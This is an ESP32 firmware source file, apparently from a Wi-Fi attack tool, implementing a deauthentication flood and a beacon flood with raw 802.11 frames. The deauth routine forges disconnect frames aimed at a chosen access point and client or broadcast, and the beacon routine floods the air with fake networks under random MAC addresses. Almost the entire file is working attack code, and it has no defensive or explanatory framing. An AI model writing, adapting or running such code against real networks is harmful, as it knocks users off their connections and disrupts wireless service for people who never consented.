#include "wifi_attacks.h"
#include <esp_wifi.h>
#include <esp_random.h>

// Internal helper to transmit raw 802.11 frames safely
static inline bool raw_wifi_tx(const uint8_t* frame, int len) {
    wifi_mode_t mode;
    if (esp_wifi_get_mode(&mode) != ESP_OK) return false;
    if (mode != WIFI_MODE_STA && mode != WIFI_MODE_APSTA) {
        esp_wifi_set_mode(WIFI_MODE_STA);
        esp_wifi_start();
        delay(20);
    }
    return esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false) == ESP_OK;
}

void startDeauthFlood(const uint8_t* target_bssid, const uint8_t* target_sta) {
    if (!target_bssid) return;

    // 802.11 Deauth Frame Template
    uint8_t frame[26] = {
        0xc0, 0x00, 0x3a, 0x01, 
        0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 
        0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 
        0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 
        0x00, 0x00, 
        0x07, 0x00 
    };

    memcpy(&frame[16], target_bssid, 6); // BSSID

    if (target_sta && memcmp(target_sta, "\xff\xff\xff\xff\xff\xff", 6) != 0) {
        // AP to STA
        memcpy(&frame[4], target_sta, 6);
        memcpy(&frame[10], target_bssid, 6);
        for (int i = 0; i < 3; i++) raw_wifi_tx(frame, sizeof(frame));

        // STA to AP
        memcpy(&frame[4], target_bssid, 6);
        memcpy(&frame[10], target_sta, 6);
        for (int i = 0; i < 3; i++) raw_wifi_tx(frame, sizeof(frame));
    } else {
        // Broadcast Deauth from AP
        memcpy(&frame[4], "\xff\xff\xff\xff\xff\xff", 6);
        memcpy(&frame[10], target_bssid, 6);
        for (int i = 0; i < 5; i++) raw_wifi_tx(frame, sizeof(frame));
    }
}

void startBeaconFlood(uint32_t count, const std::vector<String, PsramAllocator<String>>& ssids) {
    if (ssids.empty()) return;

    uint8_t frame[128];
    const uint8_t beacon_header[24] = {
        0x80, 0x00, 0x00, 0x00, 
        0xff, 0xff, 0xff, 0xff, 0xff, 0xff, // DA (Broadcast)
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // SA
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID
    };

    for (uint32_t i = 0; i < count; i++) {
        for (const String& ssid : ssids) {
            memset(frame, 0, sizeof(frame));
            memcpy(frame, beacon_header, 24);
            
            // Generate random MAC for the AP
            uint8_t mac[6];
            esp_fill_random(mac, 6);
            mac[0] = (mac[0] & 0xFE) | 0x02; // Locally administered, unicast
            
            memcpy(&frame[10], mac, 6); // SA
            memcpy(&frame[16], mac, 6); // BSSID
            
            uint8_t* payload = frame + 24;
            memset(payload, 0, 8); payload += 8; // Timestamp
            payload[0] = 0x64; payload[1] = 0x00; payload += 2; // Beacon interval
            payload[0] = 0x11; payload[1] = 0x04; payload += 2; // Capabilities

            // SSID IE
            uint8_t slen = ssid.length();
            if (slen > 32) slen = 32;
            payload[0] = 0x00; payload[1] = slen;
            memcpy(&payload[2], ssid.c_str(), slen); payload += 2 + slen;
            
            // DS Parameter Set (Channel 1)
            payload[0] = 0x03; payload[1] = 0x01; payload[2] = 0x01; payload += 3;

            raw_wifi_tx(frame, payload - frame);
            delay(1);
        }
    }
}

void stopFloods() {
    // Placeholder for teardown if flood timers need explicit hardware clearing
}